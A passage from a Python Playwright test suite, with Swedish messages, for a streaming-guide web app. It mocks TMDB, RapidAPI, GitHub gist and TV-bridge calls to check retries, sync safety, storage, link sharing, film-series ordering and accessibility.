        route.fulfill(status=200, body=json.dumps({"id":999002}), content_type="application/json", headers={"access-control-allow-origin":"*"})
    pg.route(re.compile(r".*/3/movie/999002.*"), tmdb429)
    r429 = pg.evaluate("tmdbGet('/movie/999002').then(r => r.id, e => e.message)")
    check(r429 == 999002 and len(n429) == 2, f"nätanrop: 429 från TMDB försöks igen en gång ({r429}, {len(n429)} anrop)")
    # RapidAPI: 429 när dygnets kvot är slut skiljs från för många anrop på kort tid.
    sa429 = {"left": "0", "n": 0}
    def sa_limit(route):
        sa429["n"] += 1
        route.fulfill(status=429, body="{}", headers={"access-control-allow-origin":"*", "retry-after":"0.1",
            "access-control-expose-headers":"x-ratelimit-requests-remaining", "x-ratelimit-requests-remaining":sa429["left"]})
    pg.route(re.compile(r"https://streaming-availability\.p\.rapidapi\.com/limit.*"), sa_limit)
    u0 = pg.evaluate("store.get('usage', {n:0}).n")
    m0 = pg.evaluate("sa('/limit', {}).then(() => 'ok', e => e.message)")
    sa429["left"] = "7"
    m1 = pg.evaluate("sa('/limit', {}).then(() => 'ok', e => e.message)")
    u1 = pg.evaluate("store.get('usage', {n:0}).n")
    check("i morgon" in m0 and "kort tid" in m1 and sa429["n"] == 4 and u1 - u0 == 4,
          f"RapidAPI: dygnskvot och hastighetsbegränsning skiljs åt, nytt försök räknas ({m0} / {m1}, {sa429['n']} anrop, räknare +{u1 - u0})")

    # Gist-synk: går synkfilen inte att läsa skrivs gisten inte över med bara den här enhetens markeringar.
    writes = []
    def gh_trunc(route):
        r = route.request; h = {"access-control-allow-origin":"*"}
        if r.method == "OPTIONS": return route.fulfill(status=204, headers={**h, "access-control-allow-headers":"*", "access-control-allow-methods":"*"})
        if r.method in ("PATCH", "POST"): writes.append(1); return route.fulfill(status=200, body='{"id":"g1"}', content_type="application/json", headers=h)
        route.fulfill(status=200, body=json.dumps({"files":{"nytt-att-se.json":{"truncated":True,"content":"{\"v\":1,\"ma",
            "raw_url":"https://gist.githubusercontent.com/x/g1/raw/nytt-att-se.json"}}}), content_type="application/json", headers=h)
    pg.route(re.compile(r"https://api\.github\.com/gists/g1$"), gh_trunc)
    pg.route(re.compile(r"https://gist\.githubusercontent\.com/.*"), lambda route: route.fulfill(status=500, body="fel", headers={"access-control-allow-origin":"*"}))
    sy = pg.evaluate("""async () => { store.set('gistId', 'g1'); marks['movie/999003'] = { status:'want', t:Date.now() };
        await syncNow(); return [store.get('syncMsg', ''), store.get('gistId', null)]; }""")
    check("Kunde inte läsa synkfilen" in sy[0] and not writes and sy[1] == "g1", f"synk: oläslig synkfil skrivs inte över ({sy[0]}, {len(writes)} skrivningar)")
    pg.unroute(re.compile(r"https://api\.github\.com/gists/g1$"))
    # GitHubs hastighetsbegränsning kallas inte "fel token", och gisten glöms inte.
    pg.route(re.compile(r"https://api\.github\.com/gists/g1$"), lambda route: route.fulfill(status=403, body="{}",
        headers={"access-control-allow-origin":"*", "access-control-expose-headers":"x-ratelimit-remaining", "x-ratelimit-remaining":"0"}))
    sy = pg.evaluate("syncNow().then(() => [store.get('syncMsg', ''), store.get('gistId', null)])")
    check("begränsar anropen" in sy[0] and sy[1] == "g1", f"synk: hastighetsbegränsning ger rätt text och gisten glöms inte ({sy[0]})")
    pg.unroute(re.compile(r"https://api\.github\.com/gists/g1$"))
    pg.evaluate("delete marks['movie/999003']; store.set('marks', marks)")

    # Lagring: titeluppgifterna (meta) ligger i IndexedDB och gamla poster rensas.
    me = pg.evaluate("""async () => { await metaReady; meta['movie/999004'] = { lang:'en', countries:[], sv:null, t:1 };
        meta['movie/999005'] = { lang:'en', countries:[], sv:null, t:Date.now() }; saveMeta();
        const db = await bigCache.get('meta');
        return [localStorage.getItem('meta'), !!db['movie/999005'], 'movie/999004' in db, Object.keys(db).length]; }""")
    check(me[0] is None and me[1] and not me[2], f"meta sparas i IndexedDB och poster äldre än 60 dagar rensas ({me})")
    # Full lagring: markeringar som inte går att spara ger ett meddelande i stället för att tyst försvinna.
    full = pg.evaluate("""() => { const orig = Storage.prototype.setItem; let omdbGone = false;
        localStorage.setItem('omdb', '{}');
        Storage.prototype.setItem = function(k, v){ throw new DOMException('full', 'QuotaExceededError'); };
        store.warned = 0; const ok = store.set('marks', marks);
        omdbGone = localStorage.getItem('omdb') === null;
        Storage.prototype.setItem = orig; return [ok, omdbGone]; }""")
    pg.wait_for_timeout(100)
    check(full == [False, True] and "lagringen i webbläsaren är full" in pg.locator("#toast").inner_text(),
          f"full lagring: cacher rensas och användaren får veta att markeringen inte sparades ({full})")
    pg.evaluate("closeSheets()")
    pg.evaluate("closeSheets()")

    # Hinns före: tiden räknas till i dag, eller i morgon om den ligger långt bakåt.
    check(pg.evaluate("""() => { store.set('fitsBy', '23:00'); const d = h => { const x = new Date(); x.setHours(h, 30, 0, 0); return x.getTime(); };
        const t23 = new Date(d(22)); t23.setHours(23, 0, 0, 0);
        const ok1 = fitsDeadline(d(22)) === t23.getTime() && fitsDeadline(d(23)) === t23.getTime();
        store.set('fitsBy', '01:00'); const t1 = new Date(d(23)); t1.setDate(t1.getDate() + 1); t1.setHours(1, 0, 0, 0);
        const ok2 = fitsDeadline(d(23)) === t1.getTime();
        return ok1 && ok2; }"""), "Hinns före räknar ut rätt klockslag")
    # Efter midnatt: 23:00 när klockan är 00:30 har redan passerat (inte 22,5 h fram).
    check(pg.evaluate("""() => { store.set('fitsBy', '23:00'); const n = new Date(); n.setHours(0, 30, 0, 0);
        return fitsDeadline(n.getTime()) < n.getTime(); }"""), "Hinns före: 23:00 är redan passerat klockan 00:30")
    ft = pg.evaluate("""() => [followText('Anna', 'Gammal', '2009-05-01', 'Netflix', '2026-11-23'),
                             followText('Anna', 'Färsk', '2026-06-01', 'Netflix', '2026-11-23')]""")
    check(ft[0] == "Nu på Netflix: Gammal (2009), med Anna" and ft[1] == "Ny med Anna: Färsk finns på Netflix", f"följd person: äldre titlar kallas inte nya ({ft})")
    pg.evaluate("showTab('new')"); pg.wait_for_timeout(300)
    pg.evaluate("""() => { const t = new Date(Date.now() + 100*6e4); store.set('fitsBy', String(t.getHours()).padStart(2,'0') + ':' + String(t.getMinutes()).padStart(2,'0')); }""")
    pg.click("#btnLen"); pg.wait_for_timeout(100); pg.click("#lenChips [data-len='fits']")
    pg.wait_for_timeout(2500)
    vis = pg.evaluate("[...document.querySelectorAll('#list .item:not(.lenhide)')].map(c => [c.dataset.kind, fitsMinutes(c.dataset.kind, c.dataset.tid, c.dataset.len)])")
    hid = pg.evaluate("[...document.querySelectorAll('#list .item.lenhide')].map(c => fitsMinutes(c.dataset.kind, c.dataset.tid, c.dataset.len))")
    note = pg.evaluate("document.querySelector('#list + .lenNote')?.textContent || ''")
    check(vis and all(0 < m <= 100 for _, m in vis) and any(m > 100 for m in hid) and "hinns inte före" in note
          and pg.locator("#fitsBy").is_visible(), f"Hinns före visar bara det som slutar i tid ({vis[:5]}, {note})")
    pg.evaluate("setLen('all')")

    # TV-start sparar vad som startades (med påhittad TvBridge).
    tv = ctx.new_page(); tv.on("pageerror", lambda e: errs.append("JS: "+str(e)))
    tv.add_init_script("""window.TvBridge = { getTv:() => JSON.stringify({ paired:true, host:'1.2.3.4' }),
        launch:(u, id) => setTimeout(() => { window.__launched = u; window.__tvCb(id, true, ''); }, 10),
        setWatch:() => {}, checkWatchNow:() => {}, notifEnabled:() => true };""")
    tv.goto(INDEX); tv.wait_for_timeout(1500)
    tv.evaluate("""() => openDetail('x', { show:{ showType:'movie', tmdbId:'movie/710', title:'På TV', imageSet:{} },
        added:{ netflix:0 }, links:{ netflix:'https://www.netflix.com/title/710' }, approx:{} })""")
    tv.click("#detailBody a.tv"); tv.wait_for_timeout(300)
    check(tv.evaluate("window.__launched") == "https://www.netflix.com/title/710?source=30"
          and tv.evaluate("JSON.parse(localStorage.lastPlayed).id") == "movie/710", "Spela på TV sparar titeln för Såg du klart?")
    tv.evaluate("""() => { closeSheets(); openDetail('x', { show:{ showType:'movie', tmdbId:'movie/715', title:'Med trailer', imageSet:{} },
        added:{ netflix:0 }, links:{ netflix:'https://www.netflix.com/title/715' }, approx:{} }); }""")
    tv.wait_for_selector("#detailBody a.tv.trailer", timeout=3000)
    tv.click("#detailBody a.tv.trailer"); tv.wait_for_timeout(300)
    check(tv.evaluate("window.__launched") == "https://www.youtube.com/watch?v=trl715"
          and tv.evaluate("JSON.parse(localStorage.lastPlayed).id") == "movie/710", "Trailer på TV startar YouTube och räknas inte som att titeln startats")
    # 📺 Nästa på TV i filmserien: startar nästa osedda titel (Såg du klart? frågas sedan som vanligt).
    tv.evaluate("""() => { closeSheets(); cfg.ghToken = ''; window.__lp = localStorage.lastPlayed;
        setMark('tmdb:movie/1001', { show:{ showType:'movie', tmdbId:'movie/1001', title:'x', imageSet:{} }, added:{}, links:{} }, 'seen');
        openOrder('c:645'); }""")
    tv.wait_for_selector("#orderBody a.tv", timeout=4000)
    nxt = tv.locator("#orderBody a.tv").first.inner_text()
    tv.click("#orderBody a.tv"); tv.wait_for_timeout(400)
    lp = tv.evaluate("JSON.parse(localStorage.lastPlayed).id")
    tv.evaluate("""() => { setMark('tmdb:movie/1001', { show:{ showType:'movie', tmdbId:'movie/1001', title:'x', imageSet:{} }, added:{}, links:{} }, 'seen');
        localStorage.lastPlayed = window.__lp; closeSheets(); }""")
    check(nxt.startswith("📺 Nästa på TV") and lp == "movie/1002", f"filmserier: Nästa på TV startar nästa osedda titel ({nxt}, {lp})")
    # 📋 Avsnitt: TV-knappen säger vilket avsnitt som är nästa.
    tv.evaluate("""() => { eps['tv/991'] = { t:1, s:{ '1':[1] }, n:[1, 2] };
        openDetail('x', { show:{ showType:'series', tmdbId:'tv/991', title:'Serie på TV', imageSet:{} },
        added:{ netflix:0 }, links:{ netflix:'https://www.netflix.com/title/991' }, approx:{} }); }""")
    tvl = tv.locator("#detailBody a.tv:not(.trailer)").first.inner_text()
    tv.evaluate("delete eps['tv/991']; closeSheets()")
    check(tvl == "📺 Fortsätt S1 E2 på TV", f"avsnitt: TV-knappen visar nästa avsnitt ({tvl})")

    # ▶ Rätt avsnitt på TV:n: TV-knappen startar nästa avsnitt via Streaming Availabilitys länkar per avsnitt.
    tv.evaluate("""() => { closeSheets(); eps['tv/992'] = { t:1, s:{ '1':[1] }, n:[1, 2] };
        openDetail('x', { show:{ showType:'series', tmdbId:'tv/992', title:'Avsnitt på TV', imageSet:{} },
        added:{ netflix:0 }, links:{}, approx:{ netflix:true } }); }""")
    tv.click("#detailBody a.tv:not(.trailer)"); tv.wait_for_timeout(500)
    e1 = [tv.evaluate("window.__launched"), tv.evaluate("JSON.parse(localStorage.deeplinks)['netflix|tv/992']")]
    tv.evaluate("() => { eps['tv/992'].n = [2, 1]; }")
    tv.click("#detailBody a.tv:not(.trailer)"); tv.wait_for_timeout(400)
    e1.append(tv.evaluate("window.__launched"))
    check(e1 == ["https://www.netflix.com/watch/99212?source=30", "https://www.netflix.com/title/992", "https://www.netflix.com/watch/99221?source=30"],
          f"avsnitt på TV: rätt avsnitt startas, Specials räknas inte som säsong 1 ({e1})")
    # Stämmer inte antalet avsnitt mot TMDB öppnas serien i stället, utan ett extra anrop.
    n_sa = len([u for u in calls if re.search(r"/shows/tv(/|%2F)992", u)])
    e2 = tv.evaluate("""async () => { await bigCache.set('seasons|tv/992', { t:Date.now(), seasons:[{ n:1, c:3, name:'' }, { n:2, c:1, name:'' }], aired:[2, 1] });
        eps['tv/992'].n = [1, 2]; window.__launched = ''; document.querySelector('#detailBody a.tv:not(.trailer)').click();
        await new Promise(r => setTimeout(r, 400)); return window.__launched; }""")
    n_sa2 = len([u for u in calls if re.search(r"/shows/tv(/|%2F)992", u)])
    check(e2 == "https://www.netflix.com/title/992?source=30" and n_sa == n_sa2 == 1,
          f"avsnitt på TV: osäker ordning ger serien, och bara ett anrop per serie ({e2}, {n_sa}, {n_sa2})")
    # I 📋 Avsnitt finns TV-knappen för nästa avsnitt, och den startar avsnittet när antalet stämmer med TMDB.
    tv.evaluate("""() => { closeSheets(); delete eps['tv/992']; eps['tv/990'] = { t:1, s:{ '1':[1] }, n:[1, 2] };
        openDetail('x', { show:{ showType:'series', tmdbId:'tv/990', title:'Avsnittsserie', imageSet:{} },
        added:{ netflix:0 }, links:{}, approx:{ netflix:true } }); openEpisodes(tvItems['tv/990']); }""")
    tv.wait_for_selector("#epBody a.tv", timeout=4000)
    e3 = [tv.locator("#epBody a.tv").first.inner_text()]
    tv.click("#epBody a.tv"); tv.wait_for_timeout(500)
    e3.append(tv.evaluate("window.__launched"))
    tv.evaluate("() => { delete eps['tv/990']; closeSheets(); }")
    check(e3 == ["📺 Fortsätt S1 E2 på TV", "https://www.netflix.com/watch/99012?source=30"], f"avsnitt på TV: knappen i Avsnitt startar nästa avsnitt ({e3})")
    # Veckokontroll 14/12: en serie som Streaming Availability inte känner till (404) frågas inte efter vid varje tryck.
    tv.route(re.compile(r"https://streaming-availability\.p\.rapidapi\.com/shows/tv(/|%2F)993.*"),
             lambda r: (calls.append(r.request.url), r.fulfill(status=404, body="{}", content_type="application/json", headers={"access-control-allow-origin":"*"})))
    tv.evaluate("""() => { closeSheets(); eps['tv/993'] = { t:1, s:{ '1':[1] }, n:[1, 2] };
        openDetail('x', { show:{ showType:'series', tmdbId:'tv/993', title:'Okänd hos SA', imageSet:{} },
        added:{ netflix:0 }, links:{}, approx:{ netflix:true } }); }""")
    for _ in range(3):
        tv.click("#detailBody a.tv:not(.trailer)"); tv.wait_for_timeout(400)
    n404 = len([u for u in calls if re.search(r"/shows/tv(/|%2F)993", u)])
    tv.evaluate("() => { delete eps['tv/993']; closeSheets(); }")
    check(n404 == 1,
          f"avsnitt på TV: okänd serie kostar bara ett anrop per dygn ({n404} anrop)")

    # 📤 Dela till Nytt att se: tolkning av det som delas.
    ps = tv.evaluate("""() => [
        parseShared({ text:"Watch “Slow Horses” on Netflix https://www.netflix.com/title/81219087" }).query,
        parseShared({ text:"https://m.imdb.com/title/tt0816692/" }).imdb,
        parseShared({ text:"https://www.themoviedb.org/tv/1399-game-of-thrones" }).tmdbId,
        JSON.stringify(parseShared({ text:"https://youtu.be/x", subject:"SLOW HORSES Season 4 Official Trailer (2024) | Apple TV+" })),
        JSON.stringify(parseShared({ text:"https://letterboxd.com/film/dune-2021/" }))]""")
    check(ps[0] == "Slow Horses" and ps[1] == "tt0816692" and ps[2] == "tv/1399"
          and '"query":"SLOW HORSES","year":2024' in ps[3] and '"query":"dune","year":2021' in ps[4], f"dela: titel, IMDb, TMDB, trailer och adress tolkas ({ps})")
    # Delat medan appen är öppen: IMDb-länken öppnar detaljvyn direkt, med dina tjänster.
    tv.evaluate("""() => { closeSheets(); window.__share = JSON.stringify({ text:"Kolla! https://www.imdb.com/title/tt5875444/", subject:"" });
        TvBridge.takeShared = () => { const s = window.__share || ""; window.__share = ""; return s; }; window.__onShare(); }""")
    tv.wait_for_timeout(1200)
    check(tv.locator("#detail").evaluate("e => e.classList.contains('open')") and tv.evaluate("$('detail').dataset.cur") == "movie/777"
          and "Delad film" in tv.locator("#detailBody").inner_text(), "dela: IMDb-länk öppnar detaljvyn")
    check(tv.evaluate("TvBridge.takeShared()") == "", "dela: samma delning lämnas bara ut en gång")
    tv.evaluate("closeSheets(); handleShared({ text:'Watch “Slow Horses” on Netflix https://www.netflix.com/title/1' })"); tv.wait_for_timeout(1200)
    check(tv.evaluate("$('detail').classList.contains('open') && $('detail').dataset.cur") == "tv/901", "dela: en säker titelträff öppnas direkt")
    n0 = calls.count("/search/multi")
    tv.evaluate("closeSheets(); handleShared({ text:'Kolla in Fallout!' })"); tv.wait_for_timeout(1500)
    check(not tv.evaluate("$('detail').classList.contains('open')") and tv.evaluate("$('q').value") == "Fallout"
          and tv.locator("#searchResults .item").count() >= 2, "dela: osäker träff visar sökträffarna att välja bland")
    check(calls.count("/search/multi") - n0 == 1, f"dela: sökträffarna återanvänds ({calls.count('/search/multi') - n0} sökningar)")
    # En andra delning medan den första letas upp tappas inte: den senaste visas när den första är klar.
    tv.evaluate("""() => { closeSheets(); showTab('new'); handleShared({ text:'https://www.imdb.com/title/tt5875444/' });
        handleShared({ text:'https://www.themoviedb.org/tv/901' }); }""")
    tv.wait_for_timeout(2000)
    check(tv.evaluate("$('detail').classList.contains('open') && $('detail').dataset.cur") == "tv/901", "dela: en delning under pågående uppslag köas")
    # Nätanrop: svarar tjänsten men innehållet slutar komma mitt i, avbryts även läsningen med ett begripligt fel.
    body = pg.evaluate("""async () => { NET_TIMEOUT = 400; try{ const r = await net('/haenger', {}, 'TMDB'); await r.json(); return 'svar'; }
        catch(e){ return e.message; } finally{ NET_TIMEOUT = 12000; } }""")
    check(body == "Ingen kontakt med TMDB – försök igen.", f"nätanrop: tidsgränsen gäller även när svaret läses ({body})")
    # Ändras Mina tjänster under ⚙︎ märks det direkt i tjänsteuppslagen (sökning, skådespelarvy, quiz).
    sv_ch = pg.evaluate("""async () => { const old = cfg.services; const a = await myServicesFor('movie/555002');
        cfg.services = old.filter(k => k !== 'netflix'); const b = await myServicesFor('movie/555002'); cfg.services = old; return [a, b]; }""")
    check(sv_ch[0] == ["netflix"] and sv_ch[1] == [], f"tjänsteuppslag följer ändrade Mina tjänster ({sv_ch})")
    check(pg.evaluate("bigCache.set('test|x', 1)") is True, "IndexedDB: sparande säger om det lyckades")
    # Tillgänglighet: sökfältet har en etikett, och status och meddelanden läses upp av skärmläsare.
    a11y = pg.evaluate("""() => [$('q').getAttribute('aria-label'), ...['status', 'searchStatus', 'toast'].map(id => $(id)?.getAttribute('role') + '/' + $(id)?.getAttribute('aria-live')),
        document.querySelectorAll('#toast').length]""")
    check(a11y == ["Sök film, serie eller skådespelare", "status/polite", "status/polite", "status/polite", 1], f"tillgänglighet: sökfält, status och meddelanden ({a11y})")
    # YouTube-titeln för delningar hämtas med tidsgräns.
    yt_hung = []
    pg.route(re.compile(r"https://www\.youtube\.com/oembed.*"), lambda route: yt_hung.append(route))
    ytt = pg.evaluate("""async () => { NET_TIMEOUT = 300; const t0 = Date.now(); const r = await ytTitle('https://youtu.be/x'); NET_TIMEOUT = 12000; return [r, Date.now() - t0 < 3000]; }""")
    check(ytt == [None, True], f"dela: YouTube-uppslaget ger upp efter tidsgränsen ({ytt})")
    for h in yt_hung:
        try: h.abort()
        except Exception: pass
    pg.unroute(re.compile(r"https://www\.youtube\.com/oembed.*"))
    # Tryck på en bevakningsnotis i Android-appen öppnar titeln.
    tv.evaluate("closeSheets(); handleShared({ text:'https://www.themoviedb.org/movie/777', subject:'', src:'notif' })"); tv.wait_for_timeout(1200)
    check(tv.evaluate("$('detail').classList.contains('open') && $('detail').dataset.cur") == "movie/777", "notis: tryck öppnar titeln i detaljvyn")
    # Öppnas appen via Dela hämtas delningen när sidan laddats.
    sh = ctx.new_page(); sh.on("pageerror", lambda e: errs.append("JS: "+str(e)))
    sh.add_init_script("""window.TvBridge = { getTv:() => "{}", setWatch:() => {}, checkWatchNow:() => {}, notifEnabled:() => true,
        takeShared:() => { const s = sessionStorage.taken ? "" : JSON.stringify({ text:"https://www.imdb.com/title/tt5875444/" }); sessionStorage.taken = 1; return s; } };""")
    sh.goto(INDEX); sh.wait_for_timeout(2500)
    check(sh.evaluate("$('detail').classList.contains('open') && $('detail').dataset.cur") == "movie/777", "dela: delning vid start öppnar titeln")
    # Utan IndexedDB (t.ex. avstängt i webbläsaren) ligger den gamla meta-kopian kvar i localStorage
    # i stället för att raderas utan att ha flyttats.
    noidb = ctx.new_page(); noidb.on("pageerror", lambda e: errs.append("JS (utan IndexedDB): "+str(e)))
    noidb.add_init_script("""Object.defineProperty(window, 'indexedDB', { get(){ return { open(){ throw new Error('avstängt'); } }; } });
        if (!sessionStorage.metaSet){ sessionStorage.metaSet = 1; localStorage.setItem('meta', JSON.stringify({ 'movie/1': { lang:'en', countries:['US'], sv:null } })); }""")
    noidb.goto(INDEX); noidb.wait_for_timeout(1500)
    kept = noidb.evaluate("[!!localStorage.getItem('meta'), meta['movie/1']?.lang || null]")
    check(kept == [True, "en"], f"meta: gamla kopian raderas inte om IndexedDB saknas ({kept})")
    noidb.evaluate("localStorage.removeItem('meta')"); noidb.close()
    # Hushållet: en lista som inte går att läsa ger ett fel (och sparas inte) i stället för att se tom ut.
    hb = pg.evaluate("""async (code) => { try{ await hhWants({ name:'Bo', code }, true); return ['ok']; }
        catch(e){ return [e.message, bigCache.peek('hh|' + code)]; } }""", HH_BAD)
    check(hb[0].startswith("Kunde inte läsa Bos lista") and hb[1] is None, f"hushåll: oläslig lista ger fel och sparas inte ({hb})")
    # 📚 Filmserier i ordning
    pg.evaluate("closeSheets(); showTab('lists')"); pg.click("#listTabs [data-list='order']"); pg.wait_for_timeout(300)
    check(pg.locator("#listGrid [data-order='c:645']").count() == 1 and pg.locator("#listGrid [data-order='mcu']").count() == 1, "filmserier: populära serier listas")
    pg.click("#listGrid [data-order='c:645']"); pg.wait_for_timeout(1200)
    titles = pg.locator("#orderBody .olist").first.locator(".otxt b").all_inner_texts()
    check(titles == ["1. Agent 007 med rätt att döda", "2. Agent 007 ser rött", "3. Goldfinger"], f"filmserier: premiärordning ({titles})")
    check("Nästa Bond" in pg.locator("#orderBody").inner_text() and "Kommande" in pg.locator("#orderBody").inner_text(), "filmserier: kommande film visas för sig")
    check(pg.locator("#orderBody .oitem.next .otxt b").inner_text().startswith("1."), "filmserier: första filmen är Nästa")
    check(pg.locator("#orderBody .b.netflix").count() > 0, "filmserier: visar var titlarna finns")
    pg.locator("#orderBody [data-os='0']").click(); pg.wait_for_timeout(200)
    st = pg.evaluate("[marks['movie/1001']?.status, isPinned('c:645')]")
    check(st == ["seen", True] and pg.locator("#orderBody .oitem.next .otxt b").inner_text().startswith("2.") and "1 av 3 sedda" in pg.locator("#orderBody").inner_text(),
          f"filmserier: ✓ markerar som sedd, flyttar Nästa och sparar serien ({st})")
    pg.evaluate("closeSheets(); renderLists()"); pg.wait_for_timeout(300)
    check("1 av 3 sedda" in pg.locator("#listGrid").inner_text() and "Dina serier" in pg.locator("#listGrid").inner_text(), "filmserier: översikten visar hur långt du kommit")
    pg.click("#listGrid [data-order='c:2344']"); pg.wait_for_timeout(1000)
    hp = pg.evaluate("orderMem['c:2344']?.items.map(it => it.show.tmdbId)")
    check(hp == ["movie/1201"], f"filmserier: fel samlings-id söks upp på namn ({hp})")
    pg.evaluate("closeSheets()"); pg.fill("#orderQ", "Alien"); pg.wait_for_timeout(1000)
    check(pg.locator("#orderHits [data-order='c:7777']").count() == 1, "filmserier: sök efter en annan filmserie")
    pg.evaluate("openOrder('mcu')"); pg.wait_for_timeout(2500)
    first = lambda: pg.locator("#orderBody .olist").first.locator(".otxt b").first.inner_text()
    f1 = first(); pg.click("#orderBody [data-ochr='1']"); pg.wait_for_timeout(200); f2 = first()
    check(f1.startswith("1.") and f1 != f2 and pg.evaluate("orderMem.mcu.items.length") == 58, f"filmserier: Marvel i premiär- och kronologisk ordning ({f1} → {f2})")
    # Topplistor: placering med delade platser, och den titel som stämmer med namn och år väljs.
    pg.evaluate("closeSheets(); openOrder('ss100')"); pg.wait_for_timeout(3000)
    labels = pg.locator("#orderBody .olist").first.locator(".otxt b").all_inner_texts()
    check(len(labels) == 100 and labels[0].startswith("=1. ") and labels[1].startswith("2. ") and pg.evaluate("orderMem.ss100.items[1].show.tmdbId") == "movie/1402"
          and "Kommande" not in pg.locator("#orderBody").inner_text(), f"topplistor: Sight and Sound i placeringsordning ({labels[:2]}, {len(labels)} st)")
    pg.evaluate("closeSheets(); renderLists()"); pg.wait_for_timeout(300)
    txt = pg.locator("#listGrid").inner_text()
    check("Topplistor" in txt and "Filmuniversum" in txt and pg.locator("#listGrid [data-order='imdb100']").count() == 1
          and pg.locator("#listGrid [data-order='sw']").count() == 1, "filmserier: översikten har topplistor och filmuniversum")
    # Från dina listor: en sedd film ur en annan samling föreslår den samlingen.
    pg.evaluate("""() => { marks['movie/1301'] = { status:'seen', t:Date.now(), item:{ show:{ showType:'movie', tmdbId:'movie/1301', title:'Film 1301', imageSet:{} } } }; renderLists(); }""")
    pg.wait_for_timeout(1500)
    check(pg.locator("#orderFound [data-order='c:6661']").count() == 1 and "Du har sett 1" in pg.locator("#orderFound").inner_text()
          and pg.locator("#orderFound [data-order='c:645']").count() == 0, "filmserier: föreslår filmserier från det du sett")
    pg.evaluate("closeSheets(); openDetail('tmdb:movie/1003', orderMem['c:645'].items.find(it => it.show.tmdbId === 'movie/1003'))"); pg.wait_for_timeout(800)
    check(pg.locator("#openOrderLink").inner_text() == "📚 James Bond i ordning", "filmserier: detaljvyn länkar till filmserien")
    pg.click("#openOrderLink"); pg.wait_for_timeout(500)
    check(pg.locator("#orderView").evaluate("e => e.classList.contains('open')"), "filmserier: länken öppnar serien")
    pg.evaluate("closeSheets()")
    # Filmserier: nätfel under hämtningen ger ingen lista med luckor som sparas i en vecka.
    part = pg.evaluate("""async () => { const real = tmdbGet, before = bigCache.peek('order|mcu')?.t, saved = orderMem.mcu; let n = 0;
        tmdbGet = async (p, q) => { if (p.startsWith('/search/') || (p.startsWith('/movie/') && n++ % 2)) throw new Error('Ingen kontakt med TMDB'); return real(p, q); };
        try{ const d = await orderList('mcu', true);
             return [d.partial, d.items.length < 55, bigCache.peek('order|mcu')?.t === before, orderMem.mcu === saved]; }
        finally{ tmdbGet = real; } }""")
    check(part == [True, True, True, True], f"filmserier: lista med nätfel sparas inte ({part})")
    # Veckokontroll 14/12: nätfel i reservsökningen bland serier räknas också, så att listan inte sparas med en lucka.
    tvf = pg.evaluate("""async () => { const real = tmdbGet, mos = q => /man of steel/i.test(q?.query || '');
        tmdbGet = async (p, q) => { if (p === '/search/movie' && mos(q)) return { results:[] };
          if (p === '/search/tv' && mos(q)) throw new Error('Ingen kontakt med TMDB'); return real(p, q); };
        try{ const d = await fetchCurated('dceu'); return [d.partial, d.items.length]; } finally{ tmdbGet = real; } }""")
    check(tvf == [True, 16], f"filmserier: nätfel i seriesökningen räknas, så listan inte sparas med en lucka ({tvf})")
    allf = pg.evaluate("""async () => { const real = tmdbGet; tmdbGet = async () => { throw new Error('Ingen kontakt med TMDB'); };
        const r = [];
        for (const k of ['mcu', 'c:5555']){ try{ await orderList(k, true); r.push('ok'); }catch(e){ r.push(e.message); } }
        tmdbGet = real; return r; }""")
    check(allf == ["Ingen kontakt med TMDB", "Ingen kontakt med TMDB"], f"filmserier: nätfel visas som nätfel, inte som okänd serie ({allf})")
    dup = pg.evaluate("""async () => { const real = tmdbGet; let n = 0;
        tmdbGet = (p, q) => { if (p === '/collection/645') n++; return real(p, q); };
        try{ await Promise.all([orderList('c:645', true), orderList('c:645', true)]); return n; } finally{ tmdbGet = real; } }""")
    check(dup == 1, f"filmserier: samma serie hämtas bara en gång åt gången ({dup} anrop)")
    pg.evaluate("openOrder('c:645')"); pg.wait_for_timeout(1000)
    had = pg.locator("#orderBody .b.netflix").count()
    pg.evaluate("closeSheets(); window.__svc = cfg.services; cfg.services = cfg.services.filter(k => k !== 'netflix'); state.svc = new Set(cfg.services); openOrder('c:645')")
    pg.wait_for_timeout(1000)
    now = pg.locator("#orderBody .b.netflix").count()
    a11y = pg.evaluate("""() => [Math.round($('orderBody').querySelector('.ochk').getBoundingClientRect().width),
        [...document.querySelectorAll('#listGrid .orow > .m:last-child')].every(e => e.getAttribute('aria-hidden') === 'true')]""")
    pg.evaluate("closeSheets(); cfg.services = window.__svc; state.svc = new Set(cfg.services)")
    check(had > 0 and now == 0, f"filmserier: ändrade tjänster märks direkt ({had} → {now})")
    check(a11y == [44, True], f"filmserier: ✓-knappen är 44 px och › läses inte upp ({a11y})")
    mc = pg.evaluate("[MCU.length, new Set(MCU_CHRONO).size === MCU.length && MCU_CHRONO.every(n => n >= 0 && n < MCU.length), MCU[MCU_CHRONO[0]][2]]")
    check(mc == [58, True, "Eyes of Wakanda"], f"filmserier: Marvel har 2025 års animerade serier, även i kronologisk ordning ({mc})")
    # ✅ Allt på Netflix: i filmserie-vyn och i översikten.
    pg.evaluate("openOrder('c:646', 'Testserien')"); pg.wait_for_timeout(1200)
    allv = pg.locator("#orderBody .oall").all_inner_texts()
    pg.evaluate("closeSheets(); pinOrder('c:646', 'Testserien'); renderLists()"); pg.wait_for_timeout(500)
    ov = [pg.locator("#listGrid [data-order='c:646'] .oall").all_inner_texts(), pg.locator("#listGrid [data-order='c:645'] .oall").count()]
    pg.evaluate("pinOrder('c:646', '', false); renderLists()")
    # Fokus stannar på ✓-knappen i filmserien efter att listan ritats om (tangentbord och skärmläsare).
    pg.evaluate("openOrder('c:646', 'Testserien')"); pg.wait_for_selector("#orderBody [data-os='1']", timeout=3000)
    pg.click("#orderBody [data-os='1']"); pg.wait_for_timeout(150)
    of = pg.evaluate("() => { const a = document.activeElement?.dataset?.os || null; redraws.orderView(); return [a, document.activeElement?.dataset?.os || null]; }")
    pg.click("#orderBody [data-os='1']"); pg.wait_for_timeout(100); pg.evaluate("closeSheets()")
    check(of == ["1", "1"], f"filmserier: fokus stannar på ✓ efter omritning ({of})")
    check(allv == ["✅ Allt på Netflix – perfekt för en maraton"] and ov == [["✅ Allt på Netflix"], 0], f"filmserier: Allt på Netflix visas ({allv}, {ov})")
    # 📋 Avsnitt: bocka av, nästa avsnitt, hela säsongen och synk.
    pg.evaluate("""() => { closeSheets(); openDetail('tmdb:tv/990', { show:{ showType:'series', tmdbId:'tv/990', title:'Avsnittsserie', imageSet:{} },
        added:{ netflix:0 }, links:{}, approx:{}, search:true }); }""")
    pg.click("#openEpsLink"); pg.wait_for_selector("#epBody [data-ee]", timeout=4000)
    ep1 = [pg.locator("#epBody [data-es]").count(), pg.locator("#epBody [data-ee]").count()]
